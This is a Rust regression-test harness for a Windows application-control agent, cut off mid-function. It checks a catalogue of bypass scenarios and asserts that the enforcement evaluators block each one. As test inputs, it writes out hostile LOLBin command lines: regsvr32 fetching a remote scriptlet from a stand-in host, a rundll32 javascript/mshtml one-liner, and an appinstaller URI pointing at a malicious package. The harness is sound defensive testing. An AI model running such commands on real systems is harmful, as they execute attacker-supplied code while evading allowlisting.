//! Automated bypass regression suite harness (#230).
//!
//! Loads `tests/bypass/scenarios.yaml`, validates schema integrity, >= 60 unique
//! `BYP-*` IDs, threat-model cross-references, and honest `requires_driver`
//! tagging, then executes every pure-Rust / user-mode bypass assertion directly
//! against Palisade's enforcement evaluators (plus a negative control meta-test).

#![forbid(unsafe_code)]
#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::collections::{BTreeMap, BTreeSet};
use std::path::PathBuf;
use std::sync::Arc;

use palisade_agent::enforce::capabilities::{
    CapabilityPolicyConfig, FallbackCondition, FallbackStateMachine, FilterInstance,
    ImageTrustContext, InteropTable, RuntimeProbeInput, compute_capabilities,
};
use palisade_agent::enforce::com::{
    ComActivationRequest, ComIndex, ComProvider, ComRegistration, ComRule, ProxyPolicy,
    RegistryHive, evaluate_com_activation, evaluate_proxy_invocation, extract_proxy_invocation,
};
use palisade_agent::enforce::dll::{
    DllAuditFinding, DllDecisionReason, DllEvaluator, DllPolicyConfig, HostMatcher,
    HostProcessInfo, HostScopedDllRule, LibraryInheritanceMode, LibraryLoadRequest, LibraryMatcher,
};
use palisade_agent::enforce::dotnet::{
    DotnetDynamicPolicy, DotnetEvaluator, DotnetLoadEvent, EmittedAssemblyMode, ReflectionLoadMode,
    ReflectionMethod,
};
use palisade_agent::enforce::packaged::{
    AppInstallerRequest, PackagedAppliesTo, PackagedDecisionReason, PackagedEvaluator,
    PackagedOperation, PackagedPolicyConfig, PackagedRequest, PackagedRule, PackagedRuleKind,
};
use palisade_agent::health::selftest_e8::{
    E8ExecutionMode, E8FileType, E8ProbeExecutor, E8ProbeOutcome, E8ProbeSpec, E8RunContext,
    E8SelfTestRunner, ExecutionGuardState, IsmControlStatus,
};
use palisade_agent::inventory::drivers::{
    DriverInventoryItem, DriverSource, DriverStartType, compute_pending_reboot_blocks,
    validate_driver_rule,
};
use palisade_agent::policy_cache::{BoundedSink, Enforcement, PolicyCache};
use palisade_core::driver_abi::{
    AccessKind, DriverFailureMode, EnforcementStrategy, MAX_ABI_PATH_BYTES,
    PROCESS_FLAG_REPARENTED, ProcessCreateMsg, SafeModeBehaviour, VerdictAction, VerdictRequest,
};
use palisade_core::platform::{Clock, MonotonicTime, UtcTime};
use palisade_core::{ObjectType, RuleId};
use palisade_fileid::fsctx::reparse::AppExecLink;
use palisade_fileid::fsctx::{PathForms, normalize_win32};
use palisade_fileid::package::installed::{
    AliasError, InstalledPackage, InstalledPackages, InstalledSignatureKind,
};
use palisade_fileid::package::{Application, PackageVersion};
use palisade_fileid::pe::{
    Checksum, CoffHeader, DebugInfo, DllCharacteristics, DriverClass, FileCharacteristics,
    ImportInfo, ImportedFunction, ImportedModule, Machine, OptionalHeader, PeFormat, PeInfo,
    Section, SectionCharacteristics, Subsystem, analyze_hvci_readiness,
};
use palisade_policy::engine::EngineConfig;
use palisade_policy::model::{
    Action, Criterion, Effects, EnforcementOverride, Field, Match, Operator, Rule, RuleMetadata,
};
use palisade_proto::driver::CapabilityAlert;
use palisade_proto::driver::bootcache::{
    BootCacheEntry, BootCacheError, BootCacheSnapshot, decode as decode_boot_cache,
    encode as encode_boot_cache,
};
use palisade_proto::events::Timestamp;
use yaml_rust2::{Yaml, YamlLoader};

fn repo_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("..")
}

fn load_scenarios() -> Vec<Yaml> {
    let path = repo_root().join("tests/bypass/scenarios.yaml");
    let text = std::fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("failed to read {}: {e}", path.display()));
    let docs = YamlLoader::load_from_str(&text).expect("scenarios.yaml must be valid YAML");
    assert_eq!(docs.len(), 1, "scenarios.yaml must contain one document");
    let root = &docs[0];
    assert_eq!(root["schema_version"].as_i64(), Some(1));
    root["scenarios"]
        .as_vec()
        .expect("`scenarios` must be a YAML sequence")
        .clone()
}

fn defined_threat_ids() -> BTreeSet<String> {
    let path = repo_root().join("docs/security/threat-model.md");
    let text = std::fs::read_to_string(&path).expect("threat-model.md must exist");
    let mut ids = BTreeSet::new();
    for line in text.lines() {
        let trimmed = line.trim();
        if let Some(inner) = trimmed.strip_prefix('|')
            && let Some(first_cell) = inner.split('|').next()
        {
            let id = first_cell.trim();
            if id.starts_with("T-") && id.chars().filter(|&c| c == '-').count() == 2 {
                ids.insert(id.to_owned());
            }
        }
    }
    ids
}

#[test]
fn bypass_catalogue_has_at_least_60_unique_valid_scenarios_and_valid_threat_ids() {
    let scenarios = load_scenarios();
    let known_threats = defined_threat_ids();
    assert!(
        known_threats.len() >= 150,
        "expected full #219 threat catalogue, found {}",
        known_threats.len()
    );

    let mut seen_ids = BTreeSet::new();
    let mut categories = BTreeSet::new();
    let mut driver_only_count = 0usize;

    for (idx, item) in scenarios.iter().enumerate() {
        let id = item["id"]
            .as_str()
            .unwrap_or_else(|| panic!("scenario #{idx} missing string `id`"));
        assert!(
            id.starts_with("BYP-"),
            "scenario #{idx} id `{id}` must start with `BYP-`"
        );
        assert!(
            seen_ids.insert(id.to_owned()),
            "duplicate scenario id `{id}`"
        );

        let title = item["title"]
            .as_str()
            .unwrap_or_else(|| panic!("{id}: missing `title`"));
        assert!(!title.trim().is_empty(), "{id}: empty title");

        let category = item["category"]
            .as_str()
            .unwrap_or_else(|| panic!("{id}: missing `category`"));
        categories.insert(category.to_owned());

        let threat_ids = item["threat_ids"]
            .as_vec()
            .unwrap_or_else(|| panic!("{id}: missing `threat_ids` sequence"));
        assert!(
            !threat_ids.is_empty(),
            "{id}: must reference at least one threat ID (#230)"
        );
        for tid in threat_ids {
            let tid_str = tid
                .as_str()
                .unwrap_or_else(|| panic!("{id}: non-string threat ID"));
            assert!(
                known_threats.contains(tid_str),
                "{id}: references unknown threat ID `{tid_str}` not in docs/security/threat-model.md"
            );
        }

        let requires_driver = item["requires_driver"]
            .as_bool()
            .unwrap_or_else(|| panic!("{id}: missing boolean `requires_driver`"));
        if requires_driver {
            driver_only_count += 1;
            let tracking = item["tracking_issues"]
                .as_vec()
                .unwrap_or_else(|| panic!("{id}: requires_driver=true must list tracking_issues"));
            let has_driver_issue = tracking
                .iter()
                .filter_map(Yaml::as_str)
                .any(|issue| issue == "#110" || issue == "#111");
            assert!(
                has_driver_issue,
                "{id}: requires_driver=true must link #110 or #111"
            );
        }

        assert!(
            item["preconditions"].is_hash(),
            "{id}: missing `preconditions` map"
        );
        let steps = item["steps"]
            .as_vec()
            .unwrap_or_else(|| panic!("{id}: missing `steps` list"));
        assert!(!steps.is_empty(), "{id}: empty steps");

        let expected = &item["expected"];
        let outcome = expected["outcome"]
            .as_str()
            .unwrap_or_else(|| panic!("{id}: missing expected.outcome"));
        assert!(
            matches!(outcome, "blocked" | "audited" | "allowed"),
            "{id}: invalid expected.outcome `{outcome}`"
        );
        assert!(
            expected["event_type"].as_str().is_some(),
            "{id}: missing expected.event_type"
        );
    }

    assert!(
        seen_ids.len() >= 60,
        "acceptance criterion requires >= 60 bypass scenarios, found {}",
        seen_ids.len()
    );
    assert!(
        driver_only_count > 0,
        "driver-only kernel scenarios must be explicitly tagged requires_driver: true"
    );

    for required_cat in [
        "e8_file_types",
        "writable_paths",
        "lolbins",
        "filesystem_tricks",
        "modify_after_allow",
        "toctou",
        "dll_hijack",
        "com_hijack",
        "packaged_apps",
        "dotnet_reflection",
        "powershell",
        "tamper",
        "clock_rollback",
        "safe_mode",
        "policy_integrity",
        "update_integrity",
        "kernel_drivers",
    ] {
        assert!(
            categories.contains(required_cat),
            "missing required #230 scenario category `{required_cat}`"
        );
    }
}

#[test]
fn pure_rust_bypass_assertions_all_pass_with_negative_control() {
    let scenarios = load_scenarios();
    let checks: BTreeMap<&str, fn()> = BTreeMap::from([
        (
            "e8_all_16_types_blocked",
            check_e8_all_16_types_blocked as fn(),
        ),
        ("writable_path_denied", check_writable_path_denied as fn()),
        ("proxy_control_exe_cpl", check_proxy_control_exe_cpl as fn()),
        (
            "proxy_regsvr32_remote_scriptlet",
            check_proxy_regsvr32_remote_scriptlet as fn(),
        ),
        (
            "proxy_rundll32_js_and_renamed",
            check_proxy_rundll32_js_and_renamed as fn(),
        ),
        ("fs_ads_normalization", check_fs_ads_normalization as fn()),
        (
            "fs_short_name_fail_closed",
            check_fs_short_name_fail_closed as fn(),
        ),
        (
            "fs_case_folding_normalization",
            check_fs_case_folding_normalization as fn(),
        ),
        (
            "fs_trailing_dot_space_normalization",
            check_fs_trailing_dot_space_normalization as fn(),
        ),
        (
            "fs_device_and_globalroot_normalization",
            check_fs_device_and_globalroot_normalization as fn(),
        ),
        ("fs_unc_normalization", check_fs_unc_normalization as fn()),
        (
            "fs_volume_guid_normalization",
            check_fs_volume_guid_normalization as fn(),
        ),
        (
            "bootcache_usn_invalidation_and_tamper",
            check_bootcache_usn_invalidation_and_tamper as fn(),
        ),
        (
            "dll_sideloading_blocked",
            check_dll_sideloading_blocked as fn(),
        ),
        ("dll_host_scoped_rule", check_dll_host_scoped_rule as fn()),
        (
            "dll_search_order_hijack",
            check_dll_search_order_hijack as fn(),
        ),
        (
            "dll_elevated_hijack_guard",
            check_dll_elevated_hijack_guard as fn(),
        ),
        (
            "com_hkcu_shadow_detected",
            check_com_hkcu_shadow_detected as fn(),
        ),
        ("com_clsid_allowlist", check_com_clsid_allowlist as fn()),
        (
            "packaged_developer_sideload_blocked",
            check_packaged_developer_sideload_blocked as fn(),
        ),
        (
            "packaged_alias_hijack_blocked",
            check_packaged_alias_hijack_blocked as fn(),
        ),
        (
            "packaged_appinstaller_remote_blocked",
            check_packaged_appinstaller_remote_blocked as fn(),
        ),
        (
            "dotnet_all_nine_reflection_blocked",
            check_dotnet_all_nine_reflection_blocked as fn(),
        ),
        (
            "abi_reparented_process_flagged",
            check_abi_reparented_process_flagged as fn(),
        ),
        (
            "clock_rollback_expiry_final",
            check_clock_rollback_expiry_final as fn(),
        ),
        (
            "safe_mode_enforcement_and_alert",
            check_safe_mode_enforcement_and_alert as fn(),
        ),
        (
            "coexistence_unknown_higher_altitude",
            check_coexistence_unknown_higher_altitude as fn(),
        ),
        (
            "abi_overlong_path_bounded",
            check_abi_overlong_path_bounded as fn(),
        ),
        (
            "fallback_fail_secure_timeout_denies",
            check_fallback_fail_secure_timeout_denies as fn(),
        ),
        (
            "driver_hvci_and_filepath_policy_check",
            check_driver_hvci_and_filepath_policy_check as fn(),
        ),
    ]);

    let mut executed = BTreeSet::new();
    for item in &scenarios {
        if let Some(check_name) = item["pure_rust_check"].as_str() {
            let func = checks
                .get(check_name)
                .unwrap_or_else(|| panic!("unimplemented pure_rust_check `{check_name}`"));
            if executed.insert(check_name.to_owned()) {
                func();
            }
        }
    }
    assert_eq!(
        executed.len(),
        checks.len(),
        "every registered pure-Rust bypass check must be referenced by scenarios.yaml"
    );

    // Negative control meta-test (#230): when enforcement is disabled on the SAME
    // policy-backed executor, E8 self-test MUST fail (plus mock-executor aggregation check).
    check_negative_control_detects_disabled_enforcement();
    check_mock_executor_live_aggregation();
}

struct FixedClock(i64);
impl Clock for FixedClock {
    fn now_utc(&self) -> UtcTime {
        UtcTime(self.0)
    }
    fn monotonic(&self) -> MonotonicTime {
        MonotonicTime(0)
    }
}

struct BlockingExecutor;
impl E8ProbeExecutor for BlockingExecutor {
    fn execute_probe(
        &self,
        _probe: &E8ProbeSpec,
        _location: &str,
    ) -> (E8ProbeOutcome, Option<String>) {
        (E8ProbeOutcome::Blocked, Some("enforced".into()))
    }
}

/// Enforcement-backed E8 positive control (#25): runs all 16 E8 file types across
/// all standard locations through the real `PolicyCacheProbeExecutor` with an
/// enforcing policy snapshot and verifies every probe is predicted blocked while
/// honestly tagged `PolicySimulation` (never inflating live `overall_pass`).
fn check_e8_all_16_types_blocked() {
    let cache = PolicyCache::unenrolled(EngineConfig::default(), Arc::new(BoundedSink::new(16)));
    cache.storage_failed(Enforcement::Palisade);

    let runner = E8SelfTestRunner::default();
    assert_eq!(runner.probes().len(), 16);
    let key = [0x3cu8; 32];
    let report = runner
        .run_policy_simulation(
            &cache,
            &FixedClock(1_800_000_000_000_000),
            "bypass-suite-host",
            ExecutionGuardState::default(),
            None,
            &key,
        )
        .unwrap();
    assert_eq!(
        report.payload.execution_mode,
        E8ExecutionMode::PolicySimulation
    );
    assert!(
        report.payload.simulation_all_blocked,
        "enforcing policy must block all 16 E8 file types across all locations"
    );
    assert!(
        !report.payload.overall_pass,
        "policy simulation must never claim a live execution overall_pass"
    );
    assert!(report.verify_signature(&key).unwrap());
}

/// Enforcement-backed E8 negative control (#25): runs the EXACT SAME
/// `PolicyCacheProbeExecutor` with enforcement relaxed (first-install audit mode)
/// and verifies that relaxing enforcement flips the outcomes to `Executed` and
/// fails ISM-1657 / ISM-1870 / ISM-1871.
fn check_negative_control_detects_disabled_enforcement() {
    let cache = PolicyCache::unenrolled(EngineConfig::default(), Arc::new(BoundedSink::new(16)));
    // Switch the emergency policy from Enforce (`Palisade`) to non-enforcing Audit (`NativeOnly`).
    cache.storage_failed(Enforcement::NativeOnly);
    let runner = E8SelfTestRunner::default();
    let key = [0x3cu8; 32];
    let report = runner
        .run_policy_simulation(
            &cache,
            &FixedClock(1_800_000_000_000_000),
            "bypass-suite-host",
            ExecutionGuardState::default(),
            None,
            &key,
        )
        .unwrap();
    assert!(
        !report.payload.overall_pass && !report.payload.simulation_all_blocked,
        "negative control MUST fail when agent enforcement is relaxed/audit"
    );
    assert_eq!(
        report.payload.ism_controls.get("ISM-1657"),
        Some(&IsmControlStatus::Fail)
    );
    assert_eq!(
        report.payload.ism_controls.get("ISM-1870"),
        Some(&IsmControlStatus::Fail)
    );
    assert_eq!(
        report.payload.ism_controls.get("ISM-1871"),
        Some(&IsmControlStatus::Fail)
    );
    assert!(
        report
            .payload
            .results
            .iter()
            .any(|r| r.file_type == E8FileType::Exe && r.outcome == E8ProbeOutcome::Executed)
    );
}

/// Mock-executor aggregation test confirming live `E8ProbeOutcome::Blocked`
/// aggregates into `overall_pass = true` and `Pass` for ISM-1657/1870/1871 while
/// leaving ISM-1582 `NotAssessed`.
fn check_mock_executor_live_aggregation() {
    let runner = E8SelfTestRunner::default();
    let key = [0x3cu8; 32];
    let report = runner
        .run(
            &BlockingExecutor,
            &FixedClock(1_800_000_000_000_000),
            E8RunContext {
                host_id: "bypass-suite-live".into(),
                policy_version: 1,
                policy_snapshot_sha256: "00".repeat(32),
                guard: ExecutionGuardState::default(),
                annual_ruleset_validation_verified: None,
            },
            &key,
        )
        .unwrap();
    assert_eq!(
        report.payload.execution_mode,
        E8ExecutionMode::LiveExecution
    );
    assert!(report.payload.overall_pass);
    assert_eq!(
        report.payload.ism_controls.get("ISM-1657"),
        Some(&IsmControlStatus::Pass)
    );
    assert_eq!(
        report.payload.ism_controls.get("ISM-1870"),
        Some(&IsmControlStatus::Pass)
    );
    assert_eq!(
        report.payload.ism_controls.get("ISM-1871"),
        Some(&IsmControlStatus::Pass)
    );
    assert_eq!(
        report.payload.ism_controls.get("ISM-1582"),
        Some(&IsmControlStatus::NotAssessed)
    );
    assert!(report.verify_signature(&key).unwrap());
}

fn check_writable_path_denied() {
    let host = HostProcessInfo {
        pid: 100,
        image_path: r"C:\Windows\System32\svchost.exe".into(),
        sha256: Some([1; 32]),
        publisher: Some("OS Vendor".into()),
        is_elevated: true,
        is_system: true,
        approved_by_strong_identity: true,
        origin_installer_id: None,
        approved_session_id: None,
    };
    let req = LibraryLoadRequest {
        path: r"C:\Windows\Temp\evil.dll".into(),
        sha256: Some([2; 32]),
        publisher: None,
        product_name: None,
        is_resource_only: false,
        non_admin_writable: Some(true),
        origin_installer_id: None,
        loaded_from_cwd_or_app_dir: true,
    };
    let eval = DllEvaluator::new(DllPolicyConfig::default());
    let dec = eval.evaluate(&host, &req);
    assert_eq!(dec.verdict, VerdictAction::Deny);
    assert_eq!(dec.reason, DllDecisionReason::ElevatedHijackBlocked);
}

fn evaluate_proxy_library_target_denied(host_image: &str, target_path: &str) {
    let eval = DllEvaluator::new(DllPolicyConfig::default());
    let host = HostProcessInfo {
        pid: 300,
        image_path: host_image.to_owned(),
        sha256: Some([0x10; 32]),
        publisher: Some("OS Vendor".into()),
        is_elevated: false,
        is_system: false,
        approved_by_strong_identity: true,
        origin_installer_id: None,
        approved_session_id: None,
    };
    let req = LibraryLoadRequest {
        path: target_path.to_owned(),
        sha256: Some([0x99; 32]),
        publisher: None,
        product_name: None,
        is_resource_only: false,
        non_admin_writable: Some(true),
        origin_installer_id: None,
        loaded_from_cwd_or_app_dir: true,
    };
    let dec = eval.evaluate(&host, &req);
    assert_eq!(dec.verdict, VerdictAction::Deny);
    assert_eq!(dec.event_label(), "library.blocked");
}

fn check_proxy_control_exe_cpl() {
    let inv = extract_proxy_invocation("control.exe", r#"control.exe C:\Users\pal-std\evil.cpl"#)
        .unwrap();
    let dec = evaluate_proxy_invocation(&inv, &ProxyPolicy::default());
    assert_eq!(
        dec.library_targets_to_evaluate,
        vec![r"C:\Users\pal-std\evil.cpl"]
    );
    for target in &dec.library_targets_to_evaluate {
        evaluate_proxy_library_target_denied(r"C:\Windows\System32\control.exe", target);
    }
}

fn check_proxy_regsvr32_remote_scriptlet() {
    let inv = extract_proxy_invocation(
        "regsvr32.exe",
        r#"regsvr32.exe /s /n /u /i:https://evil.example/probe.sct scrobj.dll"#,
    )
    .unwrap();
    let dec = evaluate_proxy_invocation(&inv, &ProxyPolicy::default());
    assert_eq!(dec.verdict, VerdictAction::Deny);
    assert_eq!(dec.alert_tag, Some("regsvr32_remote_scriptlet"));
}

fn check_proxy_rundll32_js_and_renamed() {
    let js = extract_proxy_invocation(
        "rundll32.exe",
        r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";close()"#,
    )
    .unwrap();
    let d_js = evaluate_proxy_invocation(&js, &ProxyPolicy::default());
    assert_eq!(d_js.verdict, VerdictAction::Deny);
    assert_eq!(d_js.alert_tag, Some("rundll32_script_protocol"));

    let renamed =
        extract_proxy_invocation("rundll32.exe", r#"rundll32.exe C:\Temp\evil.txt,Entry"#).unwrap();
    let d_ren = evaluate_proxy_invocation(&renamed, &ProxyPolicy::default());
    assert_eq!(d_ren.library_targets_to_evaluate, vec![r"C:\Temp\evil.txt"]);
    for target in &d_ren.library_targets_to_evaluate {
        evaluate_proxy_library_target_denied(r"C:\Windows\System32\rundll32.exe", target);
    }
}

fn check_fs_ads_normalization() {
    let ads = normalize_win32(r"C:\Temp\notes.txt:payload.exe").unwrap();
    assert!(ads.stream().is_some(), "ADS stream name must be preserved");
}

fn check_fs_short_name_fail_closed() {
    let f = PathForms::from_original(r"C:\PROGRA~1\evil.exe");
    assert!(
        f.lexical_key().is_none(),
        "unexpanded 8.3 short name must fail closed"
    );
}

fn check_fs_case_folding_normalization() {
    let a = normalize_win32(r"c:\windows\system32\cmd.exe")
        .unwrap()
        .match_key()
        .unwrap();
    let b = normalize_win32(r"C:\Windows\System32\CMD.EXE")
        .unwrap()
        .match_key()
        .unwrap();
    assert_eq!(a, b);
}

fn check_fs_trailing_dot_space_normalization() {
    let a = normalize_win32(r"C:\Windows\System32\cmd.exe. ")
        .unwrap()
        .match_key()
        .unwrap();
    let b = normalize_win32(r"C:\Windows\System32\cmd.exe")
        .unwrap()
        .match_key()
        .unwrap();
    assert_eq!(a, b);
}

fn check_fs_device_and_globalroot_normalization() {
    let nt = PathForms::from_nt(r"\Device\HarddiskVolume3\Temp\probe.exe");
    assert!(nt.nt_path.is_some());
    assert!(nt.lexical_key().is_some());
}

fn check_fs_unc_normalization() {
    let unc = PathForms::from_original(r"\\srv.corp.example\share\probe.exe");
    assert_eq!(
        unc.network_key().as_deref(),
        Some(r"\\SRV.CORP.EXAMPLE\SHARE\PROBE.EXE")
    );
}

fn check_fs_volume_guid_normalization() {
    let vol = PathForms::from_original(
        r"\\?\Volume{01234567-89ab-cdef-0123-456789abcdef}\Temp\probe.exe",
    );
    assert!(vol.volume_guid_path.is_some());
}

fn check_bootcache_usn_invalidation_and_tamper() {
    let key = [0x77u8; 32];
    let snap = BootCacheSnapshot::new(
        5,
        2,
        1_800_000_000,
        vec![BootCacheEntry {
            volume_serial: 42,
            file_id: [0x11; 16],
            usn_or_mtime: 100,
            sha256: [0x22; 32],
            action: VerdictAction::Allow,
            policy_generation: 5,
            expires_at_unix_secs: 1_800_003_600,
        }],
    );
    let mut encoded = encode_boot_cache(&snap, &key).unwrap();
    let decoded = decode_boot_cache(&encoded, &key).unwrap();
    // In-place overwrite bumps USN -> cache miss.
    assert!(
        decoded
            .lookup(42, [0x11; 16], 101, [0x22; 32], 1_800_000_100, 2)
            .is_none()
    );
    // Content hash change with same USN -> cache miss (#1).
    assert!(
        decoded
            .lookup(42, [0x11; 16], 100, [0x33; 32], 1_800_000_100, 2)
            .is_none()
    );
    // Tampering a single byte fails HMAC verification.
    encoded[10] ^= 0x80;
    assert_eq!(
        decode_boot_cache(&encoded, &key),
        Err(BootCacheError::AuthenticationFailed)
    );
}

fn check_dll_sideloading_blocked() {
    let eval = DllEvaluator::new(DllPolicyConfig::default());
    let host = HostProcessInfo {
        pid: 200,
        image_path: r"C:\Users\pal-std\Temp\signed_host.exe".into(),
        sha256: Some([0x10; 32]),
        publisher: Some("CN=Trusted Vendor".into()),
        is_elevated: false,
        is_system: false,
        approved_by_strong_identity: true,
        origin_installer_id: None,
        approved_session_id: None,
    };
    let attacker_dll = LibraryLoadRequest {
        path: r"C:\Users\pal-std\Temp\sideload.dll".into(),
        sha256: Some([0x99; 32]),
        publisher: None,
        product_name: None,
        is_resource_only: false,
        non_admin_writable: Some(true),
        origin_installer_id: None,
        loaded_from_cwd_or_app_dir: true,
    };
    assert_eq!(
        eval.evaluate(&host, &attacker_dll).verdict,
        VerdictAction::Deny
    );
}

fn check_dll_host_scoped_rule() {
    let eval = DllEvaluator::new(DllPolicyConfig {
        inheritance_mode: LibraryInheritanceMode::Off,
        rules: vec![HostScopedDllRule {
            rule_id: "only-host-a".into(),
            action: VerdictAction::Allow,
            is_blocklist: false,
            exempt_from_elevated_hijack_check: false,
            host: HostMatcher::PathGlob {
                pattern: r"*\host_a.exe".into(),
            },
            library: LibraryMatcher::Sha256 { digest: [0x55; 32] },
        }],
        ..Default::default()
    });
    let host_b = HostProcessInfo {
        pid: 201,
        image_path: r"C:\Apps\host_b.exe".into(),
        sha256: None,
        publisher: None,
        is_elevated: false,
        is_system: false,
        approved_by_strong_identity: false,
        origin_installer_id: None,
        approved_session_id: None,
    };
    let lib = LibraryLoadRequest {
        path: r"C:\Apps\plugin.dll".into(),
        sha256: Some([0x55; 32]),
        publisher: None,
        product_name: None,
        is_resource_only: false,
        non_admin_writable: Some(false),
        origin_installer_id: None,
        loaded_from_cwd_or_app_dir: true,
    };
    assert_eq!(eval.evaluate(&host_b, &lib).verdict, VerdictAction::Deny);
}

fn check_dll_search_order_hijack() {
    let eval = DllEvaluator::new(DllPolicyConfig {
        block_search_order_hijack: true,
        ..Default::default()
    });
    let host = HostProcessInfo {
        pid: 202,
        image_path: r"C:\Apps\app.exe".into(),
        sha256: None,
        publisher: None,
        is_elevated: false,
        is_system: false,
        approved_by_strong_identity: false,
        origin_installer_id: None,
        approved_session_id: None,
    };
    let lib = LibraryLoadRequest {
        path: r"C:\Users\pal-std\Downloads\version.dll".into(),
        sha256: None,
        publisher: None,
        product_name: None,
        is_resource_only: false,
        non_admin_writable: Some(true),
        origin_installer_id: None,
        loaded_from_cwd_or_app_dir: true,
    };
    let dec = eval.evaluate(&host, &lib);
    assert_eq!(dec.verdict, VerdictAction::Deny);
    assert!(matches!(
        dec.audit_findings.as_slice(),
        [DllAuditFinding::SearchOrderHijack { .. }]
    ));
}

fn check_dll_elevated_hijack_guard() {
    check_writable_path_denied();
}

fn check_com_hkcu_shadow_detected() {
    let mut idx = ComIndex::new();
    idx.upsert(ComRegistration {
        clsid: "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}".into(),
        appid: None,
        display_name: None,
        inproc_server32: Some(r"C:\Windows\System32\oleacc.dll".into()),
        local_server32: None,
        hive: RegistryHive::Hklm,
    });
    idx.upsert(ComRegistration {
        clsid: "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}".into(),
        appid: None,
        display_name: None,
        inproc_server32: Some(r"C:\Users\pal-std\evil_com.dll".into()),
        local_server32: None,
        hive: RegistryHive::Hkcu,
    });
    assert_eq!(idx.detect_hkcu_shadows().len(), 1);
}

fn check_com_clsid_allowlist() {
    let rules = vec![ComRule {
        id: "allow-xml".into(),
        action: VerdictAction::Allow,
        is_blocklist: false,
        clsid: "{F5078F32-C551-11D3-89B9-0000F81FE221}".into(),
        appid: None,
        display_name_glob: None,
        server_binary_sha256: None,
        server_binary_publisher: None,
        host_glob: None,
        provider: ComProvider::ScriptHost,
    }];
    let unapproved = ComActivationRequest {
        clsid: "{72C24DD5-D70A-438B-8A42-98424B88AFB8}".into(),
        appid: None,
        display_name: Some("WScript.Shell".into()),
        server_binary_path: None,
        server_binary_sha256: None,
        server_binary_publisher: None,
        host_process: r"C:\Windows\System32\wscript.exe".into(),
        provider: ComProvider::ScriptHost,
    };
    assert_eq!(
        evaluate_com_activation(&rules, &unapproved).0,
        VerdictAction::Deny
    );
}

fn check_packaged_developer_sideload_blocked() {
    let mut pkg = InstalledPackage::from_identity(
        "Dev.SideLoad",
        "CN=Developer Test",
        PackageVersion(1, 0, 0, 0),
        "x64",
        "",
    );
    pkg.signature_kind = InstalledSignatureKind::Developer;
    let eval = PackagedEvaluator::new(PackagedPolicyConfig::default());
    let dec = eval.evaluate(&PackagedRequest {
        operation: PackagedOperation::Install,
        package: pkg,
        is_development_mode_loose_folder: true,
        parent_app_allowed: false,
    });
    assert_eq!(dec.verdict, VerdictAction::Deny);
    assert_eq!(
        dec.reason,
        PackagedDecisionReason::DeveloperSideloadingBlocked
    );
}

fn check_packaged_alias_hijack_blocked() {
    let mut pkg = InstalledPackage::from_identity(
        "Corp.App",
        "CN=Corp Publisher",
        PackageVersion(1, 0, 0, 0),
        "x64",
        "",
    );
    pkg.install_location =
        Some(normalize_win32(r"C:\Program Files\WindowsApps\Corp.App_1.0.0.0_x64").unwrap());
    pkg.applications.push(Application {
        id: Some("App".into()),
        executable: Some(r"bin\app.exe".into()),
        entry_point: None,
    });
    let installed = InstalledPackages {
        packages: vec![pkg.clone()],
        incomplete: false,
    };
    let hijacked_alias = AppExecLink {
        version: 3,
        package_family_name: pkg.family_name.clone(),
        app_user_model_id: format!("{}!App", pkg.family_name),
        target_path: r"C:\Users\pal-std\AppData\Local\WindowsApps\evil.exe".into(),
        extra: Vec::new(),
    };
    let eval = PackagedEvaluator::new(PackagedPolicyConfig::default());
    assert_eq!(
        eval.evaluate_alias(&hijacked_alias, &installed),
        Err(AliasError::TargetMismatch)
    );
}

fn check_packaged_appinstaller_remote_blocked() {
    let pkg = InstalledPackage::from_identity(
        "Corp.App",
        "CN=Corp Publisher",
        PackageVersion(1, 0, 0, 0),
        "x64",
        "",
    );
    let eval = PackagedEvaluator::new(PackagedPolicyConfig {
        rules: vec![PackagedRule {
            id: "allow-corp".into(),
            action: VerdictAction::Allow,
            is_blocklist: false,
            applies_to: PackagedAppliesTo::Both,
            kind: PackagedRuleKind::ByPfn {
                pattern: "Corp.App_*".into(),
            },
        }],
        ..Default::default()
    });
    let dec = eval.evaluate_app_installer(&AppInstallerRequest {
        descriptor_uri: r"C:\Users\pal-std\Downloads\evil.appinstaller".into(),
        main_package_uri: "http://evil.example/pkg.msix".into(),
        update_uri: None,
        additional_uris: Vec::new(),
        target_package: pkg,
    });
    assert_eq!(dec.verdict, VerdictAction::Deny);
    assert_eq!(
        dec.reason,
        PackagedDecisionReason::AppInstallerUntrustedRemoteUri
    );
}

fn check_dotnet_all_nine_reflection_blocked() {
    let eval = DotnetEvaluator::new(DotnetDynamicPolicy {
        reflection_load: ReflectionLoadMode::Block,
        emitted_assemblies: EmittedAssemblyMode::BlockUnsigned,
        ..Default::default()
    });
    for method in ReflectionMethod::ALL {
        let ev = DotnetLoadEvent {
            host_path: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(),
            host_sha256: None,
            host_publisher: None,
            assembly_name: "Payload".into(),
            mvid: None,
            backing_path: None,
            is_dynamic: method.is_emitted(),
            is_signed: false,
            assembly_sha256: None,
            method: Some(method),
            size_bytes: 4096,
            user_sid: "S-1-5-21-1-1001".into(),
            verified_serializer_provenance: false,
        };
        let dec = eval.evaluate(&ev);
        assert_eq!(dec.verdict, VerdictAction::Deny);
        assert!(dec.amsi_detected);
    }
}

fn check_abi_reparented_process_flagged() {
    let msg = ProcessCreateMsg::new(1, 5000, 400, 9999);
    assert_ne!(msg.flags & PROCESS_FLAG_REPARENTED, 0);
    assert_eq!(msg.creator_pid, 9999);
}

fn check_clock_rollback_expiry_final() {
    let snap = BootCacheSnapshot::new(
        1,
        1,
        1_800_000_000,
        vec![BootCacheEntry {
            volume_serial: 1,
            file_id: [1; 16],
            usn_or_mtime: 1,
            sha256: [1; 32],
            action: VerdictAction::Allow,
            policy_generation: 1,
            expires_at_unix_secs: 1_800_001_000,
        }],
    );
    // At expiry time, entry is expired.
    assert!(
        snap.lookup(1, [1; 16], 1, [1; 32], 1_800_001_000, 1)
            .is_none()
    );
    // Rolling the wall clock backwards while the persisted monotonic floor is at expiry
    // MUST NOT revive the expired entry.
    assert!(
        snap.lookup_with_floor(1, [1; 16], 1, [1; 32], 1_800_000_500, 1_800_001_000, 1)
            .is_none()
    );
    // Rolling wall clock prior to snapshot creation also fails closed.
    assert!(
        snap.lookup(1, [1; 16], 1, [1; 32], 1_799_999_000, 1)
            .is_none()
    );
}

fn check_safe_mode_enforcement_and_alert() {
